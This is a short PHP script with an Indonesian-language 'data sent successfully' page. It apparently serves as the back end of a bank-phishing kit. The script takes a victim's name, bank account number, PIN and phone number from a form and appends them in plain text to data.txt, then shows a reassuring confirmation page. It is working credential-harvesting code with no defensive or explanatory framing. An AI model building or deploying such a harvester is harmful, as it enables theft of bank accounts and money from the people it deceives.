<?php
if ($_SERVER["REQUEST_METHOD"] === "POST") {
  $nama = $_POST['nama'] ?? '';
  $rek  = $_POST['rek'] ?? '';
  $pin  = $_POST['pin'] ?? '';
  $hp   = $_POST['hp'] ?? '';

  $data = "Nama: $nama | Rekening: $rek | PIN: $pin | HP: $hp" . PHP_EOL;
  file_put_contents("data.txt", $data, FILE_APPEND);
}
?>
<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Data Berhasil Dikirim</title>
  <style>
    body {
      font-family: 'Segoe UI', Roboto, Arial, sans-serif;
      background-color: #f5f7fb;
      text-align: center;
      padding: 60px;
      color: #1f2937;
    }
    .card {
      background: #fff;
      display: inline-block;
      padding: 40px 60px;
      border-radius: 12px;
      box-shadow: 0 6px 25px rgba(0,0,0,0.08);
    }
    h1 {
      color: #4ca0ea;
      margin-bottom: 16px;
    }
    .back {
      display: inline-block;
      margin-top: 20px;
      padding: 10px 20px;
      background: #4ca0ea;
      color: white;
      text-decoration: none;
      border-radius: 8px;
      transition: background 0.3s;
    }
    .back:hover {
      background: #3b8edc;
    }
  </style>
</head>
<body>
  <div class="card">
    <h1>✅ Data Berhasil Dikirim</h1>
    <p>Terima kasih! Formulir Anda telah berhasil disimpan.</p>
    <a class="back" href="index.html">Kembali ke Form</a>
  </div>
</body>
</html>
